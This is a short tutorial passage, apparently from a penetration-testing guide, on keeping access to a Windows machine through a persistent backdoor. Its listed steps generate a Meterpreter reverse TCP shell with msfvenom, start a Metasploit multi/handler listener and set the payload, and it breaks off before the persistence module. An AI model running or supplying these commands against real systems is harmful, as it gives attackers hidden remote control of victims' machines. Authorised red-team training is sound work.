There are a quite a few ways to maintain access on a machine or network we will be covering a fairly simple way of maintaining access by first setting up a meterpreter shell and then using the persistence metasploit module allowing us to create a backdoor service in the system that will give us an instant meterpreter shell if the machine is ever shutdown or reset.

1. msfvenom -p windows/meterpreter/reverse_tcp LHOST= LPORT= -f exe -o shell.exe -- this will generate a basic windows meterpreter reverse tcp shell.
2. use exploit/multi/handler - this will create a listener on the port that you set it on.
3. Configure our payload to be a windows meterpreter shell: -- set payload windows/meterpreter/reverse_tcp


